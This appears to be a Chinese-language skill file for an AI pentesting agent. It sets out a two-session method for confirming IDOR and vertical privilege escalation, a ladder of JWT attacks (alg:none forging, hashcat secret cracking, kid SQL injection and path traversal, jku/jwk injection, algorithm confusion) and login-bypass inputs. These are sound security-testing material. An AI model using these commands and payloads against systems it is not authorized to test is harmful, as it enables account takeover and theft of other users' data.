---
name: web-access-control-deep
description: 判断某个接口/对象引用是否存在越权（IDOR / 垂直越权 / BOLA）或认证绕过时调用。含双会话对照法、id 枚举策略、JWT 攻击阶梯——越权类漏洞不靠 payload 技巧，靠对照实验，本 skill 给的就是这套实验设计。
---

# 越权与认证绕过深挖（IDOR / 垂直越权 / JWT）

**适用**：意图指向"某接口能不能越权访问"、"这个 id 是不是别人的"、"普通用户能不能调管理接口"、"JWT 能不能伪造"。

**核心认知**：越权类漏洞**不需要花哨 payload**，需要的是**严格的对照实验**。一次请求返回 200 不算越权——必须证明"这个资源本来不该给我"。

---

## 一、铁律

| 规则 | 说明 |
|---|---|
| **必须双身份对照** | 只用 A 的 token 请求 A 的资源 → 正常，什么也证明不了。必须用 **B 的 token** 请求 **A 的资源** |
| **必须确认资源归属** | 先以 A 身份列出"我的资源"，拿到确定的 A 的 id；不能瞎猜 id 然后说"能访问就是越权" |
| **必须测全 HTTP 动词** | GET 通过不等于越权：POST/PUT/PATCH/DELETE 常漏鉴权。**写操作越权比读危害大** |
| **404 vs 403 都要记** | 返回 403=有鉴权（安全）；返回 404=可能隐藏；返回 200+数据=越权确认；返回 200+空=需进一步判断 |
| **一次 200 不等于确认** | 要对比"B 访问自己资源"与"B 访问 A 资源"的响应体，看是否真的拿到了 A 的业务数据 |

---

## 二、双会话对照法（本 skill 的核心实验）

### 2.1 准备两个身份

```bash
# 身份 A（受害者/资源所有者）
TOKEN_A="..."
# 身份 B（攻击者，与 A 同权限级别）
TOKEN_B="..."

# 验证两个 token 确实不同身份
curl -s -H "Authorization: Bearer $TOKEN_A" http://TARGET/api/me
curl -s -H "Authorization: Bearer $TOKEN_B" http://TARGET/api/me
# 两条返回的 user_id 必须不同，否则实验无效
```

**没有两个账号？** 用 `record_fact` 记为 `inferred` 嫌疑点并说明"缺双身份无法验证"，交规划者决定是否注册第二账号。**禁止**无对照就报越权。

### 2.2 建立 A 的资源清单

```bash
# 以 A 身份列出 A 的资源，记下真实 id
curl -s -H "Authorization: Bearer $TOKEN_A" http://TARGET/api/orders        # 订单列表
curl -s -H "Authorization: Bearer $TOKEN_A" http://TARGET/api/documents     # 文档列表
curl -s -H "Authorization: Bearer $TOKEN_A" http://TARGET/api/users/me      # 自己的资料
```

### 2.3 逐个资源做交叉请求

```bash
ID_A="<A 的真实资源 id>"

# ① B 访问 A 的资源（核心测试）
curl -s -o /tmp/cross.json -w "%{http_code} %{size_download}\n" \
  -H "Authorization: Bearer $TOKEN_B" "http://TARGET/api/orders/$ID_A"

# ② 对照组：B 访问自己的资源（证明 B 的 token 有效且行为正常）
curl -s -o /tmp/self.json -w "%{http_code} %{size_download}\n" \
  -H "Authorization: Bearer $TOKEN_B" "http://TARGET/api/orders/$ID_B"

# ③ 关键对比：cross 的响应体里是否真的含 A 的业务数据
cat /tmp/cross.json | head -30
```

**判定矩阵**：

| cross 状态 | cross 内容 | 结论 |
|---|---|---|
| 200 | 含 A 的数据 | **越权确认** |
| 200 | 空 / 只有 id 无敏感字段 | 需再测其他字段或写操作 |
| 403 | — | 有鉴权，安全 |
| 404 | — | 可能是隐藏式鉴权，试相邻 id |
| 302 到登录 | — | 会话无效，检查 token |

### 2.4 测全动词（关键，最容易漏）

```bash
for m in GET POST PUT PATCH DELETE; do
  code=$(curl -s -o /dev/null -w "%{http_code}" -X $m \
    -H "Authorization: Bearer $TOKEN_B" -H "Content-Type: application/json" \
    -d '{"name":"idor-test"}' "http://TARGET/api/orders/$ID_A")
  echo "$m -> $code"
done
```

**写操作越权（PUT/PATCH/DELETE 返回 200）比读越权严重得多**——这是"修改/删除他人数据"，直接对应 high/critical。

---

## 三、id 枚举策略（拿不到 A 的 id 时）

| id 类型 | 枚举方法 |
|---|---|
| **自增整数** | ±1、±2、±100 试探；从自己 id 往上/下扫 |
| **UUID v4** | 无法枚举，去找泄漏点：其他接口响应、JS 文件、邮件链接、公开分享页、GraphQL introspection |
| **短 hash / 短链** | 同上，另查 `/s/{code}`、`/share/{code}` 类路由 |
| **可预测（时间戳/自增+盐）** | 观察自己资源的 id 生成规律反推 |
| **GraphQL node id** | base64 解码 `VXNlcjox` → `User:1`，改数字再编码 |

```bash
# GraphQL 场景：先 introspection 找带 id 参数的 query
curl -s -X POST http://TARGET/graphql -H "Content-Type: application/json" \
  -d '{"query":"{__schema{queryType{fields{name args{name}}}}}"}' | jq .

# node(id:) 直取
curl -s -X POST http://TARGET/graphql -H "Content-Type: application/json" \
  -H "Authorization: Bearer $TOKEN_B" \
  -d '{"query":"query{node(id:\"VXNlcjox\"){... on User{id email phone}}}"}'
```

---

## 四、垂直越权（普通用户 → 管理功能）

### 4.1 找管理接口

```bash
# 从 JS bundle 里找（用 katana 先爬）
katana -u http://TARGET -jc -silent | grep -iE 'admin|manage|internal|system' | head -20
# 常见路径
for p in /admin /api/admin /manage /api/v1/admin /internal /system/users; do
  code=$(curl -s -o /dev/null -w "%{http_code}" -H "Authorization: Bearer $TOKEN_B" "http://TARGET$p")
  echo "$p -> $code"
done
```

### 4.2 核心测试：用低权限 token 调管理接口

```bash
# ① 无 token（应 401）
curl -s -o /dev/null -w "no-token %{http_code}\n" http://TARGET/api/admin/users
# ② 低权限 token（应 403，若 200 = 垂直越权）
curl -s -o /tmp/v.json -w "low-token %{http_code}\n" -H "Authorization: Bearer $TOKEN_B" http://TARGET/api/admin/users
# ③ 看返回的是不是真的管理数据（用户列表、配置、密钥）
head -30 /tmp/v.json
```

### 4.3 前端权限绕过（菜单藏了不代表接口封了）

```
1. 在浏览器 devtools 里把自己 role 改 admin，看 UI 是否出现管理菜单
2. 关键：不看 UI —— 直接从 JS 里提取管理接口路径，用普通 token 直调
3. 检查返回：如果返回真实数据，前端隐藏毫无意义
```

---

## 五、JWT 攻击阶梯

### 5.1 先解析

```bash
T="<token>"
echo $T | cut -d. -f1 | base64 -d 2>/dev/null; echo   # header
echo $T | cut -d. -f2 | base64 -d 2>/dev/null; echo   # payload
```

看：`alg` 是什么、有无 `kid`、有无 `jku`/`x5u`、payload 里有没有 `role`/`isAdmin`/`tenant_id`。

### 5.2 第 1 级 — alg:none

```bash
# header 改 {"alg":"none","typ":"JWT"}，payload 保持或改 role
H=$(printf '{"alg":"none","typ":"JWT"}' | base64 -w0 | tr '+/' '-_' | tr -d '=')
P=$(echo $T | cut -d. -f2)
FORGED="$H.$P."
curl -s -o /tmp/j.json -w "%{http_code}\n" -H "Authorization: Bearer $FORGED" http://TARGET/api/me
# 变体：alg 大小写 None/NONE/nOnE
```

### 5.3 第 2 级 — 弱密钥爆破

```bash
# 保存 token 到文件
echo "$T" > /tmp/jwt.txt
# 用 SecLists 的常见密钥字典
hashcat -m 16500 /tmp/jwt.txt /opt/wordlists/passwords-100k.txt --quiet
# 命中后：
hashcat -m 16500 /tmp/jwt.txt /opt/wordlists/passwords-100k.txt --show
# 用爆破出的密钥伪造（python）
python3 -c "
import jwt
print(jwt.encode({'sub':'admin','role':'admin'}, '<CRACKED>', algorithm='HS256'))"
```

### 5.4 第 3 级 — kid 注入

```
情形 1（路径穿越读文件）: {"alg":"HS256","kid":"../../../../dev/null"}
  → 用空字符串做密钥签名

情形 2（SQL 注入）: {"alg":"HS256","kid":"aaa' UNION SELECT 'knownsecret'-- -"}
  → 密钥变成 knownsecret

情形 3（命令注入）: {"alg":"HS256","kid":"/dev/null"}
```

### 5.5 第 4 级 — 头注入（jku / x5u / jwk）

```
jku: 指向自己控制的 JWKS（需要 OOB，用 interactsh 拿域名）
x5u: 指向自签证书链
jwk: 直接把公钥塞进 header（需要算法为 RS256 且服务端信任 header 里的 jwk）
```

### 5.6 第 5 级 — 算法混淆（RS256 → HS256）

```
1. 拿到服务端公钥（/jwks.json 或 /.well-known/jwks.json）
2. header 改 alg=HS256
3. 用【公钥内容字符串】作为 HMAC 密钥签名
```

**判定**：任一伪造 token 能拿到 `200` 且返回真实用户数据 → **确认**。仅返回 401/403 → 记该级失败，进下一级。

---

## 六、会话与认证绕过其他手法

```bash
# 数组注入（PHP 弱比较）
username[]=admin&password[]=admin
# 类型混淆
{"username":"admin","password":true}
# 大小写 / 尾部空格
"ADMIN" / "admin " / "admin\t"
# 参数覆盖（后端取最后一个或第一个）
username=attacker&username=admin
# 认证后 ID 优先
{"userId":123,"email":"attacker@x.com"}   # 后端用 userId 而非会话身份
```

**判定标准统一**：成功进入 `200` 且能拿到只有管理员才有的数据/权限 → 确认。仅"登录成功"但无特权数据 → 不够。

---

## 七、取证与写回

```
vulnclass 取值：
  idor            → 水平越权（同权限跨用户）
  authz           → 垂直越权 / 功能级越权
  jwt             → JWT 伪造
  auth-bypass     → 认证绕过

severity 建议：
  critical → 写/删他人数据、JWT 伪造进管理后台、跨租户
  high     → 读他人敏感数据（PII、订单、文档内容）
  medium   → 读到非敏感字段、仅能枚举存在性
  low      → 仅能确认 id 存在
```

**证据必须包含两组请求**：
```
traffic_refs = [
  {traffic_id:"<A 自己访问自己的请求>", role:"baseline", note:"A 正常访问自己的资源"},
  {traffic_id:"<B 访问 A 的请求>", role:"proof", note:"B 用自己 token 拿到 A 的数据"}
]
```

排除时（做了对照但未成功）：
```
record_fact(
  summary="<接口> 的 <id 参数> 未发现越权",
  detail="已完成双会话对照：B 访问 A 的 id 返回 403/404；测了 GET/POST/PUT/PATCH/DELETE 五种动词；尝试相邻 id ±1/±100；GraphQL node id 无该 query",
  evidence="cross 请求命令 + 状态码",
  confidence="observed"  ← 做过对照且结果明确时可用 observed
)
```

**注意**：越权类排除可以给 `observed`（对照实验是确定性证据），这与注入类的"猜"不同。

---

## 八、完成定义

- [ ] 已确认双身份可用（两个 token 的 /me 返回不同 id）
- [ ] 已建立受害者资源清单（真实 id，非猜测）
- [ ] 已完成交叉请求：B → A 的资源，并记录了响应体内容
- [ ] 已测全 GET/POST/PUT/PATCH/DELETE 五动词
- [ ] 若垂直越权方向：已从 JS 提取管理路径并用低权限 token 直调
- [ ] 若涉及 JWT：至少试过 alg:none 与弱密钥爆破两级
- [ ] 确认 → `report_finding` 带 baseline + proof 双流量
- [ ] 排除 → `record_fact` 记录对照结果
